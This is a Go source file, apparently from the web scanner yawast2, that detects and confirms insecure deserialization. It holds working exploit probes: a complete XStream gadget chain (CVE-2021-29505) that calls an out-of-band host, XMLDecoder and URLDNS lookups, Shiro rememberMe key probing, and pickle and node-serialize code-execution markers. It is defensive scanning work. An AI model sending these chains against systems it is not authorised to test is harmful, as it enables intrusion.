// Package deser finds serialized objects in client input, and confirms
// that the server deserializes what a client sends.
package deser

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"math/rand/v2"
	"net/http"
	"regexp"
	"sort"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/javaser"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Check{}) }

const (
	ruleInput     = "inject.deserialization.input"
	ruleConfirmed = "inject.deserialization"
)

// Check looks at every cookie the site sets (whatever its name or length:
// sessions and "remember me" cookies are where serialized objects live),
// the cookies given with --cookie, the values of the other injection
// points, and JSON and XML request bodies, for serialized objects: Java,
// .NET BinaryFormatter, Python pickle, PHP serialize, Ruby Marshal, Json.NET
// and Java JSON with type names, tagged YAML, XStream and XMLDecoder XML;
// raw, URL-encoded, base64, hex, or gzip. Each is reported
// (inject.deserialization.input), unless the server is shown to deserialize
// what a client sends (inject.deserialization), harmlessly:
//
//   - a string the page shows, changed to a random one of the same length
//     (so the object stays valid): the page shows the new one; the server
//     loaded an object the client changed, and nothing checked it;
//   - code the format runs as it loads (pickle, node-serialize): a call
//     computing a marker only running it produces (str.upper, a sum);
//   - a type name changed to a random one: the error names it, as a class
//     loader does, or (blind) the request fails while the same change to a
//     data value doesn't (firm: an allowlist would also refuse it);
//   - plain JSON: type names the JSON libraries read (Jackson's default
//     typing, Json.NET's $type, fastjson's @type), each a random type the
//     error must name; fastjson creating a harmless class (java.util.zip.
//     CRC32) where a random one fails, or one its autoType refuses once
//     java.lang.Class has cached it (the 1.2.47 bypass);
//   - Apache Shiro's rememberMe: an empty principal collection, encrypted
//     with each published key, that Shiro doesn't delete (CVE-2016-4437);
//   - at --level intrusive, pickle that sleeps before loading the original
//     object: the response is late by as much as asked, twice.
//
// Request bodies (POST) are sent at --level intrusive. Validated on real
// runtimes (Python, PHP, Java, Ruby, Node, .NET) and open-source
// applications (vulhub's pickle app, fastjson 1.2.24 and 1.2.45, Jackson
// 2.8.8, Shiro 1.2.4, XStream 1.4.15) in test/labs/deserialization.
type Check struct{}

func (Check) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.deserialization",
		Name: "Insecure deserialization",
		Description: "Finds serialized objects (Java, .NET, pickle, PHP, Ruby, typed JSON, YAML) in cookies and " +
			"parameters, and confirms the server deserializes client changes: a changed string shown back, " +
			"harmless code run as the object loads, a client-named type looked up, or (intrusive) a delay.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates:     []engine.Escalation{engine.FormsEscalation, {Level: engine.Intrusive, Adds: "Python pickle payloads that wait."}},
		Tags:          []string{"injection", "deserialization"},
		Rules:         []string{ruleInput, ruleConfirmed},
	}
}

// carrier is a place a client sends a serialized object: a cookie, or an
// injection point.
type carrier struct {
	where string
	loc   finding.Location
	v     value
	send  func(ctx context.Context, val string) (*httpx.Exchange, error)
}

func (Check) Run(ctx context.Context, env *engine.Env) error {
	// Shiro runs on Java: its rememberMe probes (up to 40 directories, and
	// the published keys) are sent only where something shows Java.
	if !stack.Of(env).Shows(stack.Language, "java") {
		env.Note("skipped Apache Shiro's rememberMe probes: nothing the scan collected shows Java; --stack off sends them")
	} else if f := shiro(ctx, env); f != nil {
		env.Emit(*f)
	}
	confirmedAt := map[string]bool{}
	for _, c := range carriers(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if c.v.format == fmtXMLDecoder {
			xmlDecoderLookup(ctx, env, c)
		}
		if c.v.format == fmtXStream {
			xstreamLookup(ctx, env, c)
		}
		if f := confirm(ctx, env, c); f != nil {
			if f.Evidence.Data["technique"] != techLookup {
				lookupNamed(ctx, c, f)
			}
			confirmedAt[c.loc.URL+" "+c.loc.Parameter] = true
			env.Emit(*f)
			continue
		}
		if c.v.format != fmtJSON && !viewState(c.loc.Parameter) {
			env.Emit(patternFinding(c))
		}
	}
	// XML-RPC calls: a serializable value, with --oob.
	xmlrpcSerializable(ctx, env)
	// Parameters named for objects that hold none yet (see javaprobe.go).
	done := map[string]bool{}
	for _, p := range facts.InjectionPoints(env) {
		if confirmedAt[p.URL.String()+" "+p.Name] {
			done[p.Key()] = true
		}
	}
	for _, f := range javaParams(ctx, env, done) {
		env.Emit(f)
	}
	return nil
}

// xmlrpcParams is an XML-RPC call's parameter list.
var xmlrpcParams = regexp.MustCompile(`(?s)<params>`)

// xmlrpcSerializable, with --oob, adds to each XML-RPC call the scan has
// (a methodCall body) a parameter holding Apache XML-RPC's <serializable>
// extension: a URLDNS object (a HashMap holding a java.net.URL), which a
// server with the extensions on deserializes, looking the host up (Apache
// OFBiz's /webtools/control/xmlrpc, CVE-2020-9496). Nothing runs.
func xmlrpcSerializable(ctx context.Context, env *engine.Env) {
	if env.Settings.OOB == nil {
		return
	}
	seen := map[string]bool{}
	for ctx, p := range facts.EachPoint(ctx, env) {
		if p.Location != inject.LocXML || len(p.XML) == 0 || !bytes.Contains(p.XML, []byte("<methodCall")) ||
			!xmlrpcParams.Match(p.XML) || !env.AllowsPoint(p) {
			continue
		}
		key := p.Method + " " + p.URL.String()
		if seen[key] {
			continue
		}
		seen[key] = true
		p := p
		loc := finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: "serializable", ParameterIn: string(p.Location)}
		var payload string
		sent := &inject.OOBProbe{}
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			ev := inject.OOBEvidence(sent, payload, is, map[string]string{"format": "Apache XML-RPC <serializable> (Java)",
				"language": "Java", "in": "the request body", "technique": "a lookup the object made as it loaded",
				"shown": "a URLDNS object in an XML-RPC <serializable> parameter looked up the out-of-band host"})
			return finding.Finding{RuleID: ruleConfirmed, Confidence: inject.OOBConfidence(is), Location: loc, Evidence: ev}, true
		})
		if !ok {
			return
		}
		// In a struct's member: the library's parser refuses the extension's
		// namespace on a parameter's own value ("The prefix  isn't the
		// prefix, which has been defined last").
		param := `<params><param><value><struct><member><name>yawast</name><value>` +
			`<serializable xmlns="http://ws.apache.org/xmlrpc/namespaces/extensions">` +
			base64.StdEncoding.EncodeToString(javaser.URLDNS(host)) + `</serializable></value></member></struct></value></param>`
		body := xmlrpcParams.ReplaceAll(p.XML, []byte(param))
		payload = "URLDNS http://" + host + " in <serializable>"
		ctype := p.XMLType
		if ctype == "" {
			ctype = "text/xml"
		}
		for range 2 { // again if the first fails in transport: a lookup twice is harmless
			req, err := http.NewRequestWithContext(ctx, p.Method, p.URL.String(), bytes.NewReader(body))
			if err != nil {
				break
			}
			req.Header.Set("Content-Type", ctype)
			if ex, err := env.HTTP.Do(req); err == nil {
				sent.Sent(ex)
				break
			}
		}
	}
}

// xmlDecoderBody is a java.beans.XMLDecoder document and its contents.
var xmlDecoderBody = regexp.MustCompile(`(?s)(<java\b[^>]*>).*?(</java>)`)

// xmlDecoderLookup, with --oob, replaces an XMLDecoder document's contents
// with a call to InetAddress.getByName(<out-of-band host>): a decoder that
// calls what the client describes looks the host up (WebLogic's wls-wsat
// WorkContext, CVE-2017-10271). A DNS lookup, nothing else.
func xmlDecoderLookup(ctx context.Context, env *engine.Env, c carrier) {
	if env.Settings.OOB == nil || !xmlDecoderBody.Match(c.v.data) {
		return
	}
	var payload string
	sent := &inject.OOBProbe{}
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		ev := inject.OOBEvidence(sent, payload, is, map[string]string{"format": string(c.v.format), "language": language[c.v.format],
			"in": c.where, "technique": "a lookup the object made as it loaded",
			"shown": "the XMLDecoder document, replaced with a call to InetAddress.getByName, looked up the out-of-band host"})
		return finding.Finding{RuleID: ruleConfirmed, Confidence: inject.OOBConfidence(is), Location: c.loc, Evidence: ev}, true
	})
	if !ok {
		return
	}
	call := `<object class="java.net.InetAddress" method="getByName"><string>` + host + `</string></object>`
	data := xmlDecoderBody.ReplaceAll(c.v.data, []byte("${1}"+call+"${2}"))
	payload = string(data)
	// Sent again if the first try fails in transport (a connection the
	// server dropped: WebLogic): a lookup sent twice is harmless.
	for range 2 {
		if ex, err := c.send(ctx, c.v.enc.encode(data)); err == nil {
			sent.Sent(ex)
			break
		}
	}
}

// xstreamRegistry is XStream XML whose reading opens an RMI registry
// connection to {host} (port 1099): a PriorityQueue whose comparison
// reaches a JNDI BindingEnumeration over sun.rmi.registry.RegistryImpl_Stub
// (CVE-2021-29505, XStream through 1.4.16, past its deny list; vulhub's
// PoC). Only the connection is made: the host name's lookup is what the
// out-of-band server sees.
const xstreamRegistry = `<java.util.PriorityQueue serialization='custom'><unserializable-parents/><java.util.PriorityQueue><default><size>2</size></default><int>3</int><javax.naming.ldap.Rdn_-RdnEntry><type>12345</type><value class='com.sun.org.apache.xpath.internal.objects.XString'><m__obj class='string'>com.sun.xml.internal.ws.api.message.Packet@2002fc1d Content</m__obj></value></javax.naming.ldap.Rdn_-RdnEntry><javax.naming.ldap.Rdn_-RdnEntry><type>12345</type><value class='com.sun.xml.internal.ws.api.message.Packet' serialization='custom'><message class='com.sun.xml.internal.ws.message.saaj.SAAJMessage'><parsedMessage>true</parsedMessage><soapVersion>SOAP_11</soapVersion><bodyParts/><sm class='com.sun.xml.internal.messaging.saaj.soap.ver1_1.Message1_1Impl'><attachmentsInitialized>false</attachmentsInitialized><nullIter class='com.sun.org.apache.xml.internal.security.keys.storage.implementations.KeyStoreResolver$KeyStoreIterator'><aliases class='com.sun.jndi.toolkit.dir.LazySearchEnumerationImpl'><candidates class='com.sun.jndi.rmi.registry.BindingEnumeration'><names><string>aa</string><string>aa</string></names><ctx><environment/><registry class='sun.rmi.registry.RegistryImpl_Stub' serialization='custom'><java.rmi.server.RemoteObject><string>UnicastRef</string><string>{host}</string><int>1099</int><long>0</long><int>0</int><long>0</long><short>0</short><boolean>false</boolean></java.rmi.server.RemoteObject></registry><host>{host}</host><port>1099</port></ctx></candidates></aliases></nullIter></sm></message></value></javax.naming.ldap.Rdn_-RdnEntry></java.util.PriorityQueue>`

// xstreamLookup, with --oob, sends an XStream body's endpoint
// xstreamRegistry naming the out-of-band host: the lookup means XStream
// built the chain's objects (CVE-2021-29505; 1.4.17 refuses them).
func xstreamLookup(ctx context.Context, env *engine.Env, c carrier) {
	if env.Settings.OOB == nil {
		return
	}
	var payload string
	sent := &inject.OOBProbe{}
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		ev := inject.OOBEvidence(sent, payload, is, map[string]string{"format": string(c.v.format), "language": language[c.v.format],
			"in": c.where, "technique": "a lookup the object made as it loaded", "cve": "CVE-2021-29505",
			"shown": "an XStream document whose objects open an RMI registry connection (RegistryImpl_Stub, past XStream's " +
				"deny list through 1.4.16) looked up the out-of-band host"})
		// Its own key: the structural finding at the same place doesn't
		// name the CVE.
		return finding.Finding{RuleID: ruleConfirmed, Confidence: inject.OOBConfidence(is), Location: c.loc, Key: "CVE-2021-29505",
			Evidence: ev}, true
	})
	if !ok {
		return
	}
	payload = strings.ReplaceAll(xstreamRegistry, "{host}", host)
	if ex, err := c.send(ctx, c.v.enc.encode([]byte(payload))); err == nil {
		sent.Sent(ex)
	}
}

// viewState reports whether a field is ASP.NET's or JSF's view state:
// http.viewstate reports those that hold a serialized object (this check
// only reports one shown to be deserialized).
func viewState(name string) bool {
	switch strings.ToLower(name) {
	case "__viewstate", "javax.faces.viewstate", "jakarta.faces.viewstate":
		return true
	}
	return false
}

// carriers are the cookies the site's pages set, and the injection points,
// whose values hold a serialized object.
func carriers(env *engine.Env) []carrier {
	var out []carrier
	seen := map[string]bool{}
	for _, ex := range facts.SortedPages(env.KB) {
		for _, raw := range ex.Response.Header.Values("Set-Cookie") {
			hc, err := http.ParseSetCookie(raw)
			if err != nil || hc.Value == "" {
				continue
			}
			v, ok := detect(hc.Value)
			key := "cookie " + hc.Name + " " + hc.Path
			if !ok || seen[key] {
				continue
			}
			seen[key] = true
			page := ex.Request.URL.String()
			name := hc.Name
			out = append(out, carrier{
				where: "cookie " + name, v: v,
				loc: finding.Location{URL: page, Method: http.MethodGet, Parameter: name, ParameterIn: string(inject.LocCookie)},
				send: func(ctx context.Context, val string) (*httpx.Exchange, error) {
					req, err := http.NewRequestWithContext(ctx, http.MethodGet, page, nil)
					if err != nil {
						return nil, err
					}
					req.Header.Set("Cookie", name+"="+val)
					return env.HTTP.Do(req)
				},
			})
		}
	}
	// Cookies given with --cookie (a signed-in tester's), sent to the target.
	for _, part := range strings.Split(env.HTTP.Cookie(), ";") {
		name, val, ok := strings.Cut(strings.TrimSpace(part), "=")
		if !ok || val == "" {
			continue
		}
		v, ok := detect(val)
		key := "cookie " + name + " "
		if !ok || seen[key] || seen[key+"/"] {
			continue
		}
		seen[key] = true
		target := env.Target.String()
		out = append(out, carrier{
			where: "cookie " + name + " (given with --cookie)", v: v,
			loc: finding.Location{URL: target, Method: http.MethodGet, Parameter: name, ParameterIn: string(inject.LocCookie)},
			send: func(ctx context.Context, val string) (*httpx.Exchange, error) {
				req, err := http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
				if err != nil {
					return nil, err
				}
				req.Header.Set("Cookie", name+"="+val) // the client keeps this over --cookie's
				return env.HTTP.Do(req)
			},
		})
	}
	for _, p := range facts.InjectionPoints(env) {
		if !env.AllowsPoint(p) {
			continue
		}
		v, ok := detect(p.Value)
		key := string(p.Location) + " " + p.Name + " " + p.URL.Path
		if p.Location == inject.LocCookie {
			key = "cookie " + p.Name + " " // a cookie seen above
		}
		if !ok || seen[key] || seen[key+"/"] {
			continue
		}
		seen[key] = true
		out = append(out, carrier{
			where: string(p.Location) + " " + p.Name, v: v,
			loc: finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)},
			send: func(ctx context.Context, val string) (*httpx.Exchange, error) {
				req, err := p.Build(ctx, val, inject.Replace)
				if err != nil {
					return nil, err
				}
				return env.HTTP.Do(req)
			},
		})
	}
	out = append(out, bodyCarriers(env, seen)...)
	sort.SliceStable(out, func(i, j int) bool { return out[i].where < out[j].where })
	return out
}

func patternFinding(c carrier) finding.Finding {
	return finding.Finding{
		RuleID: ruleInput, Confidence: finding.ConfidenceCertain, Location: c.loc,
		Evidence: finding.Evidence{
			Highlight: c.loc.Parameter,
			Data: map[string]string{"format": string(c.v.format), "language": language[c.v.format],
				"encoding": c.v.enc.String(), "in": c.where},
		},
	}
}

func letters(n int) string { return strings.ToLower(inject.Letters(n)) }

// confirm tries each way the format allows of showing the server
// deserializes what the client sends, strongest first.
func confirm(ctx context.Context, env *engine.Env, c carrier) *finding.Finding {
	send := func(data []byte) *httpx.Exchange {
		ex, err := c.send(ctx, c.v.enc.encode(data))
		if err != nil {
			return nil
		}
		return ex
	}
	base := send(c.v.data)
	if base == nil {
		return nil
	}
	body := func(ex *httpx.Exchange) string { return string(ex.Body) }
	shown := func(s string) bool { return strings.Contains(body(base), s) }

	// Strings the page shows: changing one shows the server uses the object.
	var reflected []span
	for _, s := range dataStrings(c.v) {
		if shown(s.text(c.v.data)) {
			reflected = append(reflected, s)
		}
	}
	var jsonReflected []string
	if isJSON(c.v.format) {
		for _, s := range jsonStrings(c.v.data) {
			if shown(s) {
				jsonReflected = append(jsonReflected, s)
			}
		}
	}

	// Code run as the object loads.
	switch c.v.format {
	case fmtPickle:
		for _, s := range reflected {
			marker := "yw" + letters(10)
			if ex := send(pickleUpper(c.v.data, s, marker)); ex != nil && strings.Contains(body(ex), strings.ToUpper(marker)) &&
				!strings.Contains(body(base), strings.ToUpper(marker)) {
				return confirmed(c, ex, "code ran as the object loaded",
					fmt.Sprintf("a pickled call to str.upper(%q) replaced %q, and the page shows %q", marker, s.text(c.v.data), strings.ToUpper(marker)),
					"getattr(str, 'upper')("+marker+")")
			}
		}
	case fmtJSON:
		for _, s := range jsonReflected {
			a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // a marker
			sum := fmt.Sprintf("yw%d", a+b)
			if ex := send(nodeIIFE(c.v.data, s, a, b)); ex != nil && strings.Contains(body(ex), sum) {
				f := confirmed(c, ex, "code ran as the object loaded",
					fmt.Sprintf("node-serialize's function marker replaced %q with a function returning 'yw'+(%d+%d), and the page shows %s", s, a, b, sum),
					fmt.Sprintf("_$$ND_FUNC$$_function(){return 'yw'+(%d+%d)}()", a, b))
				f.Evidence.Data["format"] = "node-serialize (JSON with functions)"
				return f
			}
		}
		// Plain JSON: type names the JSON libraries read.
		return typedJSON(env, c, send)
	}

	// A string changed by the client, shown back (not for JSON formats:
	// any JSON parser would show it).
	if !isJSON(c.v.format) {
		for _, s := range reflected {
			marker := sameLength(s.text(c.v.data), inject.Letters)
			if marker == "" {
				continue
			}
			if ex := send(replace(c.v.data, s, marker)); ex != nil && strings.Contains(body(ex), marker) {
				return confirmed(c, ex, "the client's change to the object was used",
					fmt.Sprintf("%q in the object, changed to %q (as long, so the object stays valid), is shown on the page", s.text(c.v.data), marker),
					marker)
			}
		}
	}

	// A type the client names: looked up.
	if f := typeLookup(c, send, base); f != nil {
		return f
	}

	// Pickle that waits.
	if c.v.format == fmtPickle && env.Allows(engine.Intrusive) && base.Duration < env.Settings.TimeDelay/2 {
		res, ok, _ := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
			data := c.v.data
			if secs > 0 {
				data = pickleSleep(c.v.data, secs)
			}
			ex, err := c.send(ctx, c.v.enc.encode(data))
			if err != nil {
				return 0, err
			}
			return ex.Duration, nil
		})
		if ok {
			f := confirmed(c, base, "code ran as the object loaded",
				fmt.Sprintf("pickled time.sleep calls delayed the response as asked: %v", res.Observed), "time.sleep(n)")
			return f
		}
	}
	return nil
}

const techLookup = "the server looked up a type the client named"

// lookupNamed adds to a confirmed finding whether the server's error names
// a type the client renamed: the class lookup gadget chains need.
func lookupNamed(ctx context.Context, c carrier, f *finding.Finding) {
	types := typeNames(c.v)
	if len(types) == 0 {
		return
	}
	name := types[0].text(c.v.data)
	rnd := sameLength(name, inject.Letters)
	if rnd == "" {
		return
	}
	ex, err := c.send(ctx, c.v.enc.encode(replace(c.v.data, types[0], rnd)))
	if err != nil {
		return
	}
	if m := lookupError.FindString(text(ex)); m != "" && strings.Contains(text(ex), rnd) {
		f.Evidence.Data["type_lookup"] = fmt.Sprintf("the type %q, renamed %q, is named in the server's error (%s): it loads types the client names", name, rnd, m)
	}
}

func isJSON(f format) bool { return f == fmtJSON || f == fmtJSONNet || f == fmtJavaJSON }

// lookupError is the error of a class loader, or a deserializer, that
// can't find a type: with the type's name, it shows the lookup happened.
var lookupError = regexp.MustCompile(`(?i)ClassNotFoundException|NoClassDefFoundError|Unable to find assembly|` +
	`Could not load (?:type|file or assembly)|Type specified in JSON .{0,200}? was not resolved|Cannot find type|` +
	`undefined class/module|Can't get attribute|No module named|ModuleNotFoundError|__PHP_Incomplete_Class|` +
	`could not resolve type id|InvalidTypeIdException|CannotResolveClassException`)

// typeMutation is the object's first type name, and how to rename it (to a
// name as long, so the object stays valid).
func typeMutation(c carrier) (string, func(rnd string) []byte) {
	if c.v.format == fmtXStream || c.v.format == fmtXMLDecoder {
		name := xmlClassName(c)
		if name == "" {
			return "", nil
		}
		return name, func(rnd string) []byte { return bytes.ReplaceAll(c.v.data, []byte(name), []byte(rnd)) }
	}
	types := typeNames(c.v)
	if len(types) == 0 {
		return "", nil
	}
	t := types[0]
	return t.text(c.v.data), func(rnd string) []byte { return replace(c.v.data, t, rnd) }
}

// controlMutation changes a data value as the type name was changed: the
// object must still work, or the type's failure says nothing.
func controlMutation(c carrier, name string) []byte {
	switch {
	case c.v.format == fmtXStream || c.v.format == fmtXMLDecoder:
		for _, m := range xmlText.FindAllSubmatch(c.v.data, -1) {
			t := string(m[1])
			if !strings.Contains(name, t) {
				return bytes.Replace(c.v.data, []byte(">"+t+"<"), []byte(">"+sameLength(t, inject.Letters)+"<"), 1)
			}
		}
	case isJSON(c.v.format):
		for _, s := range jsonStrings(c.v.data) {
			if !strings.Contains(s, name) && !strings.Contains(name, s) {
				return jsonReplace(c.v.data, s, sameLength(s, inject.Letters))
			}
		}
	default:
		for _, s := range dataStrings(c.v) {
			if m := sameLength(s.text(c.v.data), inject.Letters); m != "" {
				return replace(c.v.data, s, m)
			}
		}
	}
	return nil
}

// typeLookup changes a type name the object holds to a random one of the
// same length: the error names it (certain), or the request fails while
// the same change to a data value succeeds, twice (firm).
func typeLookup(c carrier, send func([]byte) *httpx.Exchange, base *httpx.Exchange) *finding.Finding {
	name, mutate := typeMutation(c)
	rnd := sameLength(name, inject.Letters)
	if name == "" || rnd == "" {
		return nil
	}
	ex := send(mutate(rnd))
	if ex == nil {
		return nil
	}
	if m := lookupError.FindString(text(ex)); m != "" && strings.Contains(text(ex), rnd) {
		f := confirmed(c, ex, techLookup,
			fmt.Sprintf("the type %q, renamed %q, is named in the server's error (%s)", name, rnd, m), rnd)
		f.Evidence.Highlight = rnd
		return f
	}
	control := controlMutation(c, name)
	if control == nil {
		return nil
	}
	again := send(c.v.data)
	if again == nil {
		return nil
	}
	cmp := inject.NewComparer(base, again)
	broken := func(x *httpx.Exchange) bool {
		return x.Response.StatusCode >= 500 && base.Response.StatusCode < 400 || !cmp.Same(x, base)
	}
	ctl := send(control)
	if ctl == nil || ctl.Response.StatusCode >= 400 || !broken(ex) {
		return nil
	}
	ex2, ctl2 := send(mutate(sameLength(name, inject.Letters))), send(control)
	if ex2 == nil || ctl2 == nil || !broken(ex2) || ctl2.Response.StatusCode >= 400 {
		return nil
	}
	f := confirmed(c, ex, techLookup,
		fmt.Sprintf("renaming the type %q (to a random name, as long) fails (%d) while the same change to a data value doesn't (%d), twice",
			name, ex.Response.StatusCode, ctl.Response.StatusCode), rnd)
	f.Confidence = finding.ConfidenceFirm
	f.Evidence.Data["note"] = "an allowlist of types would also refuse the random name"
	return f
}

func confirmed(c carrier, ex *httpx.Exchange, how, shown, payload string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Data = map[string]string{"format": string(c.v.format), "language": language[c.v.format], "encoding": c.v.enc.String(),
		"in": c.where, "technique": how, "shown": shown}
	if strings.HasPrefix(payload, "yw") {
		ev.Highlight = payload
	}
	return &finding.Finding{RuleID: ruleConfirmed, Confidence: finding.ConfidenceCertain, Location: c.loc, Evidence: ev}
}
